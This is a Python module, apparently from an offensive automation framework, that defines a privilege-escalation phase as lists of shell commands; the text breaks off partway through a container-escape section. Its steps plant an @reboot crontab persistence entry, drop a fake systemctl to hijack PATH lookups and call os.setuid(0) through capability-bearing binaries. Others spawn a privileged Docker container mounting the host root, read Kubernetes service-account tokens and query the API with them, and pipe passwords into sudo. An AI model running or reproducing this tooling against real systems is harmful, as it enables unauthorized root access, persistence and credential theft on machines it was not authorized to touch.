#!/usr/bin/env python3
import hashlib
import json
import os
import re
import shutil
import socket
import subprocess
import sys
import time
import urllib.parse

VERSION = "2.0.0"
PHASE = {"id": "escalation", "name": "Privilege Escalation", "order": 6}
RUNNER = "script"
BINARY = "phases/escalation/escalation.py"

TIMEOUTS = {"short": 60, "normal": 600, "long": 1800, "crawl": 900}

CAPS = []


def payload_dir():
    v = os.environ.get("E84N_PAYLOAD_DIR", "").strip()
    if v:
        return os.path.abspath(v)
    d = os.environ.get("E84N_DATA_DIR", "").strip() or "./data"
    return os.path.abspath(os.path.join(d, "payloads"))


def slug(s):
    s = re.sub(r"[^A-Za-z0-9._-]+", "_", str(s or "").strip())
    return s.strip("_") or "x"


def norm(s):
    return re.sub(r"[^a-z0-9]+", "", str(s).lower())


def sha256_file(path):
    h = hashlib.sha256()
    with open(path, "rb") as f:
        for chunk in iter(lambda: f.read(65536), b""):
            h.update(chunk)
    return h.hexdigest()


def tailscale_ip():
    exe = shutil.which("tailscale")
    if not exe:
        return ""
    for attempt in (0, 1):
        try:
            r = subprocess.run([exe, "ip", "-4"], capture_output=True, text=True, timeout=10)
            for line in (r.stdout or "").splitlines():
                ip = line.strip()
                if re.match(r"^\d+\.\d+\.\d+\.\d+$", ip):
                    return ip
        except Exception:
            pass
        if attempt == 0:
            try:
                subprocess.run([exe, "up", "--accept-routes", "--timeout", "30s"],
                               capture_output=True, text=True, timeout=45)
            except Exception:
                pass
    try:
        r = subprocess.run([exe, "status", "--json"], capture_output=True, text=True, timeout=10)
        data = json.loads(r.stdout or "{}")
        for ip in (data.get("Self") or {}).get("TailscaleIPs") or []:
            if re.match(r"^\d+\.\d+\.\d+\.\d+$", ip):
                return ip
    except Exception:
        pass
    return ""


def primary_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("1.1.1.1", 53))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except Exception:
        return "127.0.0.1"


def default_lhost():
    return tailscale_ip() or primary_ip()


def default_lport():
    for p in range(9101, 9140):
        s = socket.socket()
        try:
            s.bind(("0.0.0.0", p))
            s.close()
            return str(p)
        except OSError:
            s.close()
    return "9101"


def cl(pat):
    p = pat.replace("'", "")
    return ("clean", "grep -Ei '%s' {tmp} 2>/dev/null | sort -u > {out} || true" % p)


def cap(cid, label, summary, risk, noise, inputs, ops, mitre=None, provides=None, network=True):
    CAPS.append({
        "id": cid,
        "phase": "escalation",
        "label": label,
        "summary": summary,
        "risk": risk,
        "noise": noise,
        "mitre": mitre or ["T1068", "T1548"],
        "platforms": ["linux", "windows"],
        "privileges": ["user"],
        "network": network,
        "parser": "lines",
        "timeout": 600,
        "opsec_safe": noise in ("silent", "low"),
        "schema": 3,
        "requires_artifacts": [],
        "provides": provides or ["finding:escalation"],
        "inputs": inputs,
        "operations": ops,
    })


def op(name, out, steps, inputs=None, hint="", timeout_class="normal",
       noise="low", success="", network=True, artifact=None):
    norm_inputs = []
    for item in (inputs or []):
        if isinstance(item, str):
            norm_inputs.append({"key": item, "type": "text", "required": False, "default": "", "help": item})
        elif isinstance(item, dict):
            norm_inputs.append(item)
    return {
        "name": name,
        "label": name,
        "timeout": TIMEOUTS.get(timeout_class, 600),
        "parser": "lines",
        "out_file": out,
        "inputs": norm_inputs,
        "runner": RUNNER,
        "binary": BINARY,
        "args": [],
        "output": "lines",
        "network": network,
        "post": [],
        "post_inputs": [],
        "success_regex": success,
        "failure_regex": "",
        "timeout_class": timeout_class,
        "noise": noise,
        "opsec_safe": noise in ("silent", "low"),
        "idempotent": True,
        "hint": hint,
        "artifact": artifact,
        "steps": steps,
    }


TARGET = [{"key": "target", "type": "target", "required": True}]
URL = [{"key": "url", "type": "url", "required": True}]
RHOST = [{"key": "rhost", "type": "target", "required": True}]
RHOST_CRED = RHOST + [{"key": "username", "type": "username", "required": False, "default": "administrator"},
                      {"key": "password", "type": "password", "required": False, "default": ""}]
RHOST_PAY = RHOST_CRED + [{"key": "payload", "type": "payload", "required": False}]
LOCAL = [{"key": "target", "type": "target", "required": False, "default": "127.0.0.1"}]

F_PROOF = "uid=|gid=|root:|SUCCESS|success|vulnerable|VULNERABLE|CVE-|session|root$|writable|rw"
F_HIT = "root:|uid=|SUCCESS|success|writable|rw-|CVE-|vulnerable|VULNERABLE"


def seed_l():
    return ("printf", "printf 'target=%s lhost=%s lport=%s user=%s\\n' '{target}' '{lhost}' '{lport}' \"$(id -un 2>/dev/null)\" > {tmp}")


def seed_r():
    return ("printf", "printf 'rhost=%s user=%s\\n' '{rhost}' '{username}' > {tmp}")


cap("escalation.suid-hunting", "SUID HUNTING",
    "Locate SUID and SGID binaries and identify abusable ones",
    "R1", "silent", LOCAL + [{"key": "path", "type": "path", "required": False, "default": "/"}], [
        op("Suid Sweep", "escalation_suid_hunting_suid_sweep.txt", [
            seed_l(),
            ("bash", "find {path} -xdev -perm -4000 -type f 2>/dev/null | head -200 >> {tmp}"),
            ("bash", "find {path} -xdev -perm -4000 -type f 2>/dev/null | wc -l >> {tmp}"),
            cl("^/"),
        ], timeout_class="crawl"),
        op("Sgid Sweep", "escalation_suid_hunting_sgid_sweep.txt", [
            seed_l(),
            ("bash", "find {path} -xdev -perm -2000 -type f 2>/dev/null | head -200 >> {tmp}"),
            cl("^/"),
        ], timeout_class="crawl"),
        op("Root Owned Suid", "escalation_suid_hunting_root_owned.txt", [
            seed_l(),
            ("bash", "find {path} -xdev -user root -perm -4000 -type f 2>/dev/null | head -200 >> {tmp}"),
            cl("^/"),
        ], timeout_class="crawl"),
        op("Non Standard Suid", "escalation_suid_hunting_non_standard.txt", [
            seed_l(),
            ("bash", "find {path} -xdev -perm -4000 -type f 2>/dev/null | grep -vE '^/(bin|usr/bin|usr/sbin|sbin)/' >> {tmp}"),
            cl("^/"),
        ], timeout_class="crawl"),
        op("World Writable Suid", "escalation_suid_hunting_world_writable.txt", [
            seed_l(),
            ("bash", "find {path} -xdev -perm -4002 -type f 2>/dev/null >> {tmp}"),
            cl("^/"),
        ], timeout_class="crawl"),
        op("Recent Suid", "escalation_suid_hunting_recent.txt", [
            seed_l(),
            ("bash", "find {path} -xdev -perm -4000 -type f -mtime -60 2>/dev/null >> {tmp}"),
            cl("^/"),
        ]),
        op("Gtfo Match", "escalation_suid_hunting_gtfo_match.txt", [
            seed_l(),
            ("bash", "find / -xdev -perm -4000 -type f 2>/dev/null | xargs -r -n1 basename | sort -u > {tmp}.names"),
            ("bash", "for b in $(cat {tmp}.names); do grep -qi \"^$b$\" /usr/share/gtfobins/gtfobins.txt 2>/dev/null && echo \"gtfo $b\"; done >> {tmp}"),
            ("bash", "cat {tmp}.names | head -100 >> {tmp}"),
            cl("gtfo|^[a-z0-9._-]+$"),
        ], timeout_class="crawl"),
        op("Suid Detail", "escalation_suid_hunting_detail.txt", [
            seed_l(),
            ("bash", "find / -xdev -perm -4000 -type f 2>/dev/null | head -40 | xargs -r stat -c '%a %U %G %n' >> {tmp}"),
            cl("^[0-7]{3,4} "),
        ]),
        op("Capability Sweep", "escalation_suid_hunting_caps.txt", [
            seed_l(),
            ("bash", "getcap -r / 2>/dev/null >> {tmp}"),
            cl("cap_"),
        ], timeout_class="crawl"),
        op("Suid Verify", "escalation_suid_hunting_verify.txt", [
            seed_l(),
            ("bash", "for b in /usr/bin/passwd /usr/bin/sudo /usr/bin/mount /usr/bin/find; do [ -u \"$b\" ] && stat -c '%a %U %n' \"$b\"; done >> {tmp}"),
            cl("^[0-7]{3,4} "),
        ]),
        op("Suid Exploit Hint", "escalation_suid_hunting_hint.txt", [
            seed_l(),
            ("bash", "find / -xdev -perm -4000 -type f 2>/dev/null | xargs -r -n1 basename | sort -u | grep -xE 'find|vim|nmap|awk|perl|python|bash|sh|env|less|more|cp|mv|tar|dd|tee|nano|man|ftp|gdb|strace|zip|gcc' >> {tmp}"),
            cl("^[a-z]+$"),
        ], timeout_class="crawl"),
        op("Priv Process Map", "escalation_suid_hunting_procs.txt", [
            seed_l(),
            ("bash", "ps aux | awk '$1==\"root\" {print $11}' | sort -u | head -60 >> {tmp}"),
            cl("^/"),
        ]),
    ])

cap("escalation.sudo-misconfig", "SUDO MISCONFIG",
    "Enumerate sudo rights and abuse permissive entries",
    "R1", "low", LOCAL + [{"key": "sudo-password", "type": "password", "required": False}], [
        op("Rule Listing", "escalation_sudo_misconfig_rules.txt", [
            seed_l(),
            ("bash", "sudo -n -l 2>&1 >> {tmp}"),
            ("bash", "sudo -n -ll 2>&1 >> {tmp}"),
            cl("NOPASSWD|may run|User"),
        ], success="NOPASSWD"),
        op("Sudoers Read", "escalation_sudo_misconfig_sudoers.txt", [
            seed_l(),
            ("bash", "cat /etc/sudoers 2>/dev/null >> {tmp}"),
            ("bash", "cat /etc/sudoers.d/* 2>/dev/null >> {tmp}"),
            cl("NOPASSWD|ALL|env_keep"),
        ]),
        op("Nopasswd Hunt", "escalation_sudo_misconfig_nopasswd.txt", [
            seed_l(),
            ("bash", "grep -rEi 'nopasswd' /etc/sudoers /etc/sudoers.d/ 2>/dev/null >> {tmp}"),
            cl("nopasswd"),
        ], success="NOPASSWD"),
        op("Wildcard Rules", "escalation_sudo_misconfig_wildcard.txt", [
            seed_l(),
            ("bash", "grep -rE 'ALL.*\\*|\\*.*ALL' /etc/sudoers /etc/sudoers.d/ 2>/dev/null >> {tmp}"),
            cl("\\*"),
        ]),
        op("Editor Rules", "escalation_sudo_misconfig_editor.txt", [
            seed_l(),
            ("bash", "grep -rEi 'vim|nano|less|more|man|find|awk|python|perl' /etc/sudoers /etc/sudoers.d/ 2>/dev/null >> {tmp}"),
            cl("vim|nano|less|find|awk|python"),
        ]),
        op("Env Keep", "escalation_sudo_misconfig_envkeep.txt", [
            seed_l(),
            ("bash", "sudo -n -l 2>/dev/null | grep -i env_keep >> {tmp}"),
            ("bash", "grep -rEi 'env_keep' /etc/sudoers /etc/sudoers.d/ 2>/dev/null >> {tmp}"),
            cl("env_keep"),
        ]),
        op("Sudo Version", "escalation_sudo_misconfig_version.txt", [
            seed_l(),
            ("bash", "sudo -V 2>/dev/null | head -5 >> {tmp}"),
            ("bash", "dpkg -l sudo 2>/dev/null | tail -2 >> {tmp}"),
            cl("Sudo version|sudo"),
        ]),
        op("Cve Match", "escalation_sudo_misconfig_cve.txt", [
            seed_l(),
            ("bash", "sudo -V 2>/dev/null | head -1 >> {tmp}"),
            ("searchsploit", "searchsploit --json sudo 2>/dev/null | head -60 >> {tmp}"),
            cl("CVE-|sudo"),
        ]),
        op("Sudo Proof", "escalation_sudo_misconfig_proof.txt", [
            seed_l(),
            ("bash", "sudo -n id 2>&1 >> {tmp}"),
            ("bash", "sudo -n -l 2>&1 | head -20 >> {tmp}"),
            cl("uid=|NOPASSWD"),
        ], success="uid=0"),
        op("Gtfo Sudo", "escalation_sudo_misconfig_gtfo.txt", [
            seed_l(),
            ("bash", "sudo -n -l 2>/dev/null | grep -oE '/[a-zA-Z0-9/._-]+' | xargs -r -n1 basename | sort -u >> {tmp}"),
            cl("^[a-z]+$"),
        ]),
        op("Password Prompt Test", "escalation_sudo_misconfig_pwtest.txt", [
            seed_l(),
            ("bash", "echo '{sudo-password}' | sudo -S -k id 2>&1 >> {tmp}"),
            cl("uid="),
        ]),
    ])

cap("escalation.cron-abuse", "CRON ABUSE",
    "Find writable scheduled jobs and hijack them",
    "R1", "low", LOCAL + [{"key": "name", "type": "text", "required": False, "default": "tsupd"}], [
        op("Crontab Read", "escalation_cron_abuse_crontab.txt", [
            seed_l(),
            ("bash", "crontab -l 2>&1 >> {tmp}"),
            ("bash", "cat /etc/crontab 2>/dev/null >> {tmp}"),
            cl("^[^#]"),
        ]),
        op("Cron Spool", "escalation_cron_abuse_spool.txt", [
            seed_l(),
            ("bash", "ls -la /var/spool/cron/ /var/spool/cron/crontabs/ /etc/cron.d/ /etc/cron.daily/ 2>/dev/null >> {tmp}"),
            cl("cron|rw"),
        ]),
        op("Dropins Read", "escalation_cron_abuse_dropins.txt", [
            seed_l(),
            ("bash", "cat /etc/cron.d/* 2>/dev/null >> {tmp}"),
            ("bash", "cat /etc/cron.daily/* /etc/cron.hourly/* 2>/dev/null | head -100 >> {tmp}"),
            cl("^[^#]"),
        ]),
        op("Writable Jobs", "escalation_cron_abuse_writable.txt", [
            seed_l(),
            ("bash", "find /etc/cron.d /etc/cron.daily /etc/cron.hourly /etc/cron.weekly /var/spool/cron -writable -type f 2>/dev/null >> {tmp}"),
            cl("^/"),
        ], success="writable"),
        op("Relative Paths", "escalation_cron_abuse_relative.txt", [
            seed_l(),
            ("bash", "grep -rhnE '^[^#].*[[:space:]][a-zA-Z0-9_.-]+[[:space:]]*$' /etc/crontab /etc/cron.d/ 2>/dev/null >> {tmp}"),
            cl("^[0-9*]"),
        ]),
        op("Timers", "escalation_cron_abuse_timers.txt", [
            seed_l(),
            ("bash", "systemctl list-timers --all --no-pager 2>/dev/null | head -30 >> {tmp}"),
            cl("timer"),
        ]),
        op("Writable Units", "escalation_cron_abuse_units.txt", [
            seed_l(),
            ("bash", "find /etc/systemd/system /lib/systemd/system -writable -type f 2>/dev/null >> {tmp}"),
            cl("^/"),
        ]),
        op("Anacron", "escalation_cron_abuse_anacron.txt", [
            seed_l(),
            ("bash", "cat /etc/anacrontab 2>/dev/null >> {tmp}"),
            ("bash", "ls -la /var/spool/anacron/ 2>/dev/null >> {tmp}"),
            cl("^[^#]"),
        ]),
        op("Cron Logs", "escalation_cron_abuse_logs.txt", [
            seed_l(),
            ("bash", "journalctl -u cron -n 30 --no-pager 2>/dev/null >> {tmp}"),
            ("bash", "grep -h CRON /var/log/syslog 2>/dev/null | tail -20 >> {tmp}"),
            cl("CRON|session"),
        ]),
        op("Service State", "escalation_cron_abuse_state.txt", [
            seed_l(),
            ("bash", "systemctl status cron crond 2>/dev/null | head -20 >> {tmp}"),
            cl("active|running"),
        ]),
        op("Hijack Marker", "escalation_cron_abuse_marker.txt", [
            seed_l(),
            ("bash", "printf '#!/bin/sh\\nid > /tmp/{name}-cron-proof\\n' > /tmp/{name}.sh && chmod +x /tmp/{name}.sh 2>/dev/null >> {tmp}"),
            ("bash", "printf '@reboot /tmp/{name}.sh\\n' | crontab - 2>&1 >> {tmp}"),
            ("bash", "crontab -l 2>&1 >> {tmp}"),
            cl("{name}"),
        ]),
    ])

cap("escalation.service-exploit", "SERVICE EXPLOIT",
    "Abuse writable or weakly configured systemd services",
    "R2", "low", LOCAL + [{"key": "name", "type": "text", "required": False, "default": "tsupd"}], [
        op("Running Services", "escalation_service_exploit_running.txt", [
            seed_l(),
            ("bash", "systemctl list-units --type=service --state=running --no-pager 2>/dev/null | head -40 >> {tmp}"),
            cl("running"),
        ]),
        op("Writable Units", "escalation_service_exploit_writable.txt", [
            seed_l(),
            ("bash", "find /etc/systemd/system /lib/systemd/system -writable -type f 2>/dev/null >> {tmp}"),
            cl("^/"),
        ], success="writable"),
        op("Root Exec Units", "escalation_service_exploit_rootexec.txt", [
            seed_l(),
            ("bash", "grep -rl 'User=root' /etc/systemd/system/ 2>/dev/null >> {tmp}"),
            cl("^/"),
        ]),
        op("Relative Execs", "escalation_service_exploit_relative.txt", [
            seed_l(),
            ("bash", "grep -rhE '^ExecStart=[^/]' /etc/systemd/system/ /lib/systemd/system/ 2>/dev/null | head -40 >> {tmp}"),
            cl("ExecStart"),
        ]),
        op("No Hardening", "escalation_service_exploit_nohard.txt", [
            seed_l(),
            ("bash", "for f in /etc/systemd/system/*.service; do grep -q ProtectSystem \"$f\" || echo \"$f\"; done 2>/dev/null >> {tmp}"),
            cl("^/"),
        ]),
        op("Writable Bin Paths", "escalation_service_exploit_binpaths.txt", [
            seed_l(),
            ("bash", "grep -rhE '^ExecStart=' /etc/systemd/system/ 2>/dev/null | sed 's/^ExecStart=//' | awk '{print $1}' | sort -u > {tmp}.bins"),
            ("bash", "while read -r b; do [ -w \"$b\" ] && echo \"writable $b\"; done < {tmp}.bins >> {tmp}"),
            cl("writable|^/"),
        ]),
        op("Unit Content", "escalation_service_exploit_content.txt", [
            seed_l(),
            ("bash", "cat /etc/systemd/system/{name}.service 2>/dev/null >> {tmp}"),
            cl("ExecStart|User"),
        ]),
        op("Daemon Reload", "escalation_service_exploit_reload.txt", [
            seed_l(),
            ("bash", "systemctl daemon-reload 2>&1 >> {tmp}"),
            ("bash", "systemctl status {name}.service --no-pager 2>&1 | head -15 >> {tmp}"),
            cl("Active|Loaded|not-found"),
        ]),
        op("Service Restart", "escalation_service_exploit_restart.txt", [
            seed_l(),
            ("bash", "systemctl restart {name}.service 2>&1 >> {tmp}"),
            ("bash", "systemctl is-active {name}.service 2>&1 >> {tmp}"),
            cl("active|failed"),
        ]),
        op("Root Verify", "escalation_service_exploit_rootverify.txt", [
            seed_l(),
            ("bash", "ps -eo user,pid,cmd 2>/dev/null | grep -F \"{name}\" | grep -v grep >> {tmp}"),
            cl("root"),
        ], success="root"),
        op("Service Logs", "escalation_service_exploit_logs.txt", [
            seed_l(),
            ("bash", "journalctl -u {name}.service -n 25 --no-pager 2>/dev/null >> {tmp}"),
            cl("Started|Failed|error"),
        ]),
        op("Socket Units", "escalation_service_exploit_sockets.txt", [
            seed_l(),
            ("bash", "grep -rl 'ListenStream' /etc/systemd/system/ 2>/dev/null >> {tmp}"),
            cl("^/"),
        ]),
    ])

cap("escalation.path-hijack", "PATH HIJACK",
    "Detect writable PATH entries and hijack privileged lookups",
    "R1", "low", LOCAL, [
        op("Path Dump", "escalation_path_hijack_dump.txt", [
            seed_l(),
            ("bash", "echo \"$PATH\" >> {tmp}"),
            ("bash", "printenv PATH >> {tmp}"),
            cl("/"),
        ]),
        op("Writable Dirs", "escalation_path_hijack_writable.txt", [
            seed_l(),
            ("bash", "echo \"$PATH\" | tr ':' '\\n' | while read -r d; do [ -w \"$d\" ] && echo \"writable $d\"; done >> {tmp}"),
            cl("writable"),
        ], success="writable"),
        op("Dir Perms", "escalation_path_hijack_perms.txt", [
            seed_l(),
            ("bash", "echo \"$PATH\" | tr ':' '\\n' | xargs -r stat -c '%a %U %n' 2>/dev/null >> {tmp}"),
            cl("^[0-7]{3,4} "),
        ]),
        op("Profile Path", "escalation_path_hijack_profile.txt", [
            seed_l(),
            ("bash", "grep -rn 'PATH=' /etc/profile /etc/profile.d/ ~/.bashrc ~/.profile 2>/dev/null >> {tmp}"),
            cl("PATH="),
        ]),
        op("Cron Path", "escalation_path_hijack_cronpath.txt", [
            seed_l(),
            ("bash", "grep -rn 'PATH=' /etc/crontab /etc/cron.d/ 2>/dev/null >> {tmp}"),
            cl("PATH="),
        ]),
        op("Service Relative", "escalation_path_hijack_services.txt", [
            seed_l(),
            ("bash", "grep -rhE '^ExecStart=[^/]' /etc/systemd/system/ 2>/dev/null | head -30 >> {tmp}"),
            cl("ExecStart"),
        ]),
        op("Unowned Bins", "escalation_path_hijack_unowned.txt", [
            seed_l(),
            ("bash", "find /usr/local/bin /usr/local/sbin -maxdepth 1 -nouser -type f 2>/dev/null >> {tmp}"),
            cl("^/"),
        ]),
        op("Resolution Order", "escalation_path_hijack_order.txt", [
            seed_l(),
            ("bash", "which -a python3 curl systemctl find awk 2>/dev/null >> {tmp}"),
            cl("^/"),
        ]),
        op("Process Env", "escalation_path_hijack_procenv.txt", [
            seed_l(),
            ("bash", "ps auxeww 2>/dev/null | head -20 >> {tmp}"),
            cl("PATH="),
        ]),
        op("Dry Run Hijack", "escalation_path_hijack_dryrun.txt", [
            seed_l(),
            ("bash", "printf '#!/bin/sh\\nid > /tmp/pathproof\\n' > /tmp/systemctl 2>/dev/null; chmod +x /tmp/systemctl; /tmp/systemctl >> {tmp} 2>&1"),
            ("bash", "cat /tmp/pathproof 2>/dev/null >> {tmp}"),
            cl("uid="),
        ], success="uid="),
        op("Shell Defaults", "escalation_path_hijack_defaults.txt", [
            seed_l(),
            ("bash", "getent passwd | awk -F: '{print $1\" \"$7}' | head -30 >> {tmp}"),
            cl("sh$|bash$"),
        ]),
    ])

cap("escalation.capability-abuse", "CAPABILITY ABUSE",
    "Enumerate and exploit Linux file capabilities",
    "R2", "low", LOCAL + [{"key": "pid", "type": "text", "required": False, "default": "1"}], [
        op("Cap Sweep", "escalation_capability_abuse_sweep.txt", [
            seed_l(),
            ("bash", "getcap -r / 2>/dev/null >> {tmp}"),
            cl("cap_"),
        ], timeout_class="crawl"),
        op("Bin Capabilities", "escalation_capability_abuse_bins.txt", [
            seed_l(),
            ("bash", "getcap -r /usr/bin /usr/sbin /usr/local/bin 2>/dev/null >> {tmp}"),
            cl("cap_"),
        ]),
        op("Dangerous Caps", "escalation_capability_abuse_danger.txt", [
            seed_l(),
            ("bash", "getcap -r / 2>/dev/null | grep -E 'cap_setuid|cap_setgid|cap_dac_read|cap_sys_admin|cap_sys_ptrace' >> {tmp}"),
            cl("cap_"),
        ], success="cap_setuid"),
        op("Process Caps", "escalation_capability_abuse_proc.txt", [
            seed_l(),
            ("bash", "getpcaps {pid} 2>&1 >> {tmp}"),
            ("bash", "cat /proc/{pid}/status 2>/dev/null | grep -E 'CapEff|CapPrm' >> {tmp}"),
            cl("cap_|Cap"),
        ]),
        op("Self Caps", "escalation_capability_abuse_self.txt", [
            seed_l(),
            ("bash", "capsh --print 2>/dev/null | head -20 >> {tmp}"),
            cl("cap_|Current"),
        ]),
        op("Setuid Cap Proof", "escalation_capability_abuse_proof.txt", [
            seed_l(),
            ("bash", "getcap -r / 2>/dev/null | grep cap_setuid | head -1 | awk '{print $1}' > {tmp}.bin"),
            ("bash", "b=$(cat {tmp}.bin); [ -n \"$b\" ] && \"$b\" -c 'import os;os.setuid(0);os.system(\"id\")' 2>/dev/null >> {tmp}"),
            cl("uid=0"),
        ], success="uid=0"),
        op("Cap Decode", "escalation_capability_abuse_decode.txt", [
            seed_l(),
            ("bash", "capsh --decode=$(grep CapEff /proc/self/status | awk '{print $2}') 2>/dev/null >> {tmp}"),
            cl("cap_"),
        ]),
        op("Writable Cap Bins", "escalation_capability_abuse_writable.txt", [
            seed_l(),
            ("bash", "getcap -r / 2>/dev/null | awk '{print $1}' | while read -r b; do [ -w \"$b\" ] && echo \"writable $b\"; done >> {tmp}"),
            cl("writable"),
        ]),
        op("Gtfo Cap Bins", "escalation_capability_abuse_gtfo.txt", [
            seed_l(),
            ("bash", "getcap -r / 2>/dev/null | awk '{print $1}' | xargs -r -n1 basename | sort -u >> {tmp}"),
            cl("^[a-z]+$"),
        ]),
        op("Ambient Caps", "escalation_capability_abuse_ambient.txt", [
            seed_l(),
            ("bash", "grep -E 'CapAmb|CapBnd' /proc/self/status 2>/dev/null >> {tmp}"),
            cl("Cap"),
        ]),
        op("Identity", "escalation_capability_abuse_identity.txt", [
            seed_l(),
            ("bash", "id >> {tmp} 2>&1"),
            ("bash", "uname -a >> {tmp}"),
            cl("uid=|Linux"),
        ]),
        op("Cap Exploit Artifact", "escalation_capability_abuse_artifact.txt", [
            seed_l(),
            ("bash", "printf '#!/bin/sh\\nimport os\\nos.setuid(0)\\nos.system(\"id; /bin/sh\")\\n' > {artifacts}/capsetuid.py 2>/dev/null"),
            ("bash", "cat {artifacts}/capsetuid.py >> {tmp}"),
            cl("setuid"),
        ], artifact=("{artifacts}/capsetuid.py", "py")),
    ])

cap("escalation.kernel-exploit", "KERNEL EXPLOIT",
    "Fingerprint kernel version and match privilege escalation exploits",
    "R3", "medium", LOCAL + [{"key": "rhost", "type": "text", "required": False}], [
        op("Kernel Release", "escalation_kernel_exploit_release.txt", [
            seed_l(),
            ("bash", "uname -r >> {tmp}"),
            ("bash", "uname -a >> {tmp}"),
            cl("."),
        ]),
        op("Os Release", "escalation_kernel_exploit_osrelease.txt", [
            seed_l(),
            ("bash", "cat /etc/os-release 2>/dev/null >> {tmp}"),
            ("bash", "cat /proc/version >> {tmp}"),
            cl("PRETTY_NAME|Linux version"),
        ]),
        op("Arch", "escalation_kernel_exploit_arch.txt", [
            seed_l(),
            ("bash", "uname -m >> {tmp}"),
            ("bash", "getconf LONG_BIT 2>/dev/null >> {tmp}"),
            cl("x86_64|aarch64|64"),
        ]),
        op("Kernel Packages", "escalation_kernel_exploit_pkgs.txt", [
            seed_l(),
            ("bash", "dpkg -l 2>/dev/null | grep -E 'linux-image|linux-headers' | head -20 >> {tmp}"),
            ("bash", "rpm -qa 2>/dev/null | grep -E 'kernel' | head -20 >> {tmp}"),
            cl("linux-image|kernel"),
        ]),
        op("Exploit Search", "escalation_kernel_exploit_search.txt", [
            seed_l(),
            ("bash", "uname -r | cut -d- -f1 > {tmp}.ver"),
            ("searchsploit", "searchsploit --json linux kernel 2>/dev/null | head -80 >> {tmp}"),
            cl("CVE-|kernel"),
        ]),
        op("Dirtypipe Match", "escalation_kernel_exploit_dirtypipe.txt", [
            seed_l(),
            ("bash", "uname -r | awk -F. '{if ($1==5 && ($2<16 || ($2==16 && $3<11))) print \"dirtypipe candidate\"}' >> {tmp}"),
            ("searchsploit", "searchsploit --json dirty pipe 2>/dev/null | head -40 >> {tmp}"),
            cl("dirty|CVE-2022-0847"),
        ]),
        op("Pwnkit Match", "escalation_kernel_exploit_pwnkit.txt", [
            seed_l(),
            ("bash", "pkexec --version 2>/dev/null >> {tmp}"),
            ("bash", "dpkg -l policykit-1 2>/dev/null | tail -2 >> {tmp}"),
            cl("pkexec|policykit"),
        ]),
        op("Compiler Check", "escalation_kernel_exploit_compiler.txt", [
            seed_l(),
            ("bash", "which gcc cc clang make 2>/dev/null >> {tmp}"),
            ("bash", "gcc --version 2>/dev/null | head -1 >> {tmp}"),
            cl("gcc|clang"),
        ]),
        op("Boot Images", "escalation_kernel_exploit_boot.txt", [
            seed_l(),
            ("bash", "ls -la /boot/ 2>/dev/null | head -20 >> {tmp}"),
            cl("vmlinuz|initrd"),
        ]),
        op("Dmesg Hints", "escalation_kernel_exploit_dmesg.txt", [
            seed_l(),
            ("bash", "dmesg 2>/dev/null | grep -iE 'overflow|oops|warning' | head -15 >> {tmp}"),
            cl("overflow|oops|warning"),
        ]),
        op("Remote Kernel", "escalation_kernel_exploit_remote.txt", [
            ("printf", "printf 'rhost=%s\\n' '{rhost}' > {tmp}"),
            ("nxc", "nxc smb '{rhost}' 2>&1 | head -20 >> {tmp}"),
            cl("Windows|signing|build"),
        ]),
        op("Sudo Cve", "escalation_kernel_exploit_sudocve.txt", [
            seed_l(),
            ("bash", "sudo -V 2>/dev/null | head -1 >> {tmp}"),
            ("searchsploit", "searchsploit --json sudo 2>/dev/null | head -40 >> {tmp}"),
            cl("CVE-"),
        ]),
    ])

cap("escalation.container-escape", "CONTAINER ESCAPE",
    "Detect containerisation and probe breakout vectors",
    "R2", "low", LOCAL + [{"key": "socket", "type": "file", "required": False, "default": "/var/run/docker.sock"},
                            {"key": "kube_ip", "type": "text", "required": False, "default": "10.96.0.1"}], [
        op("Dockerenv", "escalation_container_escape_dockerenv.txt", [
            seed_l(),
            ("bash", "ls -la /.dockerenv 2>/dev/null >> {tmp}"),
            ("bash", "cat /proc/1/cgroup 2>/dev/null | head -10 >> {tmp}"),
            cl("docker|kubepods|containerd"),
        ]),
        op("Socket Check", "escalation_container_escape_socket.txt", [
            seed_l(),
            ("bash", "ls -la {socket} 2>/dev/null >> {tmp}"),
            ("bash", "getent group docker 2>/dev/null >> {tmp}"),
            cl("docker.sock|docker"),
        ], success="docker.sock"),
        op("Docker Api", "escalation_container_escape_api.txt", [
            seed_l(),
            ("bash", "curl -s --max-time 10 --unix-socket {socket} http://localhost/version >> {tmp} 2>&1"),
            ("bash", "curl -s --max-time 10 --unix-socket {socket} http://localhost/containers/json >> {tmp} 2>&1"),
            cl("ApiVersion|Id|Image"),
        ], success="ApiVersion"),
        op("Spawn Privileged", "escalation_container_escape_spawn.txt", [
            seed_l(),
            ("bash", "curl -s --max-time 15 --unix-socket {socket} -X POST -H 'Content-Type: application/json' -d '{\"Image\":\"alpine\",\"Cmd\":[\"id\"],\"HostConfig\":{\"Privileged\":true,\"Binds\":[\"/:/host\"]}}' 'http://localhost/containers/create' >> {tmp} 2>&1"),
            cl("Id|image|error"),
        ]),
        op("Mounts", "escalation_container_escape_mounts.txt", [
            seed_l(),
            ("bash", "cat /proc/mounts 2>/dev/null | grep -E ' / | /host|docker' >> {tmp}"),
            cl("rw|host"),
        ]),
        op("Host Path Check", "escalation_container_escape_hostpath.txt", [
            seed_l(),
            ("bash", "ls -la /host 2>/dev/null | head -10 >> {tmp}"),
            ("bash", "ls -la /mnt/host 2>/dev/null | head -10 >> {tmp}"),
            cl("etc|root|bin"),
        ]),
        op("Sa Token", "escalation_container_escape_token.txt", [
            seed_l(),
            ("bash", "cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null | head -c 120 >> {tmp}"),
            ("bash", "cat /var/run/secrets/kubernetes.io/serviceaccount/namespace 2>/dev/null >> {tmp}"),
            cl("[A-Za-z0-9._-]{20,}"),
        ]),
        op("K8s Api", "escalation_container_escape_k8s.txt", [
            seed_l(),
            ("bash", "curl -sk --max-time 10 -H \"Authorization: Bearer $(cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null)\" https://{kube_ip}:443/api/v1/pods >> {tmp} 2>&1"),
            cl("items|pods|forbidden"),
        ]),
        op("Lxd Socket", "escalation_container_escape_lxd.txt", [
            seed_l(),
            ("bash", "ls -la /var/snap/lxd/common/lxd/unix.socket /var/lib/lxd/unix.socket 2>/dev/null >> {tmp}"),
            ("bash", "getent group lxd 2>/dev/null >> {tmp}"),
            cl("lxd"),
        ]),
        op("Seccomp", "escalation_container_escape_seccomp.txt", [
            seed_l(),
            ("bash", "grep -E 'Seccomp|NoNewPrivs' /proc/self/status >> {tmp}"),
